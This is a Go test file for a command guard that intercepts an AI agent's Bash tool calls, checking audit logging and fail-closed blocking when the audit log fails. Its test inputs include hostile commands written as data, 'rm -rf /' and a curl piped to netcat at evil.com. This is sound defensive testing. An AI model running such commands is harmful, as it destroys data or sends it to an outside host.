package guard

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

func TestApplyInterceptFailClosedOnLogError(t *testing.T) {
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skip("no test database configured")
	}
	adminDB, err := db.Open(dsn)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = adminDB.Close() })

	allowRule, err := adminDB.CreateInterceptRule("Synthetic FailClosed Allow", "tool_input", "string", "ALLOW_FAIL_CLOSED_SENTINEL", "allow", "allow sentinel", 9999, true, false, 60, "deny")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = adminDB.DeleteInterceptRule(allowRule.ID) })

	denyRule, err := adminDB.CreateInterceptRule("Synthetic FailClosed Deny", "tool_input", "string", "DENY_FAIL_CLOSED_SENTINEL", "deny", "deny sentinel", 9998, true, false, 60, "deny")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = adminDB.DeleteInterceptRule(denyRule.ID) })

	// Use a dedicated DB handle for the interceptor so we can close it after
	// warming the rule cache to inject a deterministic CreateDecidedIntercept failure.
	icDB, err := db.Open(dsn)
	if err != nil {
		t.Fatal(err)
	}
	ic := intercept.New(icDB)
	if !ic.IsToolEnabled("Bash") {
		t.Fatal("expected Bash to be enabled for intercept")
	}
	if dec, ok := ic.Match("Bash", []byte(`{"command":"echo ALLOW_FAIL_CLOSED_SENTINEL"}`)); !ok || dec.Action != "allow" {
		t.Fatalf("expected allow rule match, got ok=%t dec=%+v", ok, dec)
	}
	if err := icDB.Close(); err != nil {
		t.Fatal(err)
	}

	g := NewWithInterceptor(ic)

	// Allow decision must fail closed (block) when audit persistence fails.
	allowInput, _ := json.Marshal(map[string]string{"command": "echo ALLOW_FAIL_CLOSED_SENTINEL"})
	blocked, msg, _ := g.Hooks().PreToolUse(context.Background(), "Bash", allowInput)
	if !blocked {
		t.Fatal("expected allow decision to fail closed and block when audit log persistence fails")
	}
	if !strings.Contains(msg, "ARTEX 平台管控") {
		t.Fatalf("expected platform governance block message, got %q", msg)
	}

	// Deny decision must remain blocked even when audit persistence fails.
	denyInput, _ := json.Marshal(map[string]string{"command": "echo DENY_FAIL_CLOSED_SENTINEL"})
	blocked, msg, _ = g.Hooks().PreToolUse(context.Background(), "Bash", denyInput)
	if !blocked {
		t.Fatal("expected deny decision to remain blocked when audit log persistence fails")
	}
	if !strings.Contains(msg, "deny sentinel") {
		t.Fatalf("expected deny rule message, got %q", msg)
	}
}

var _ = hook.PreToolUse
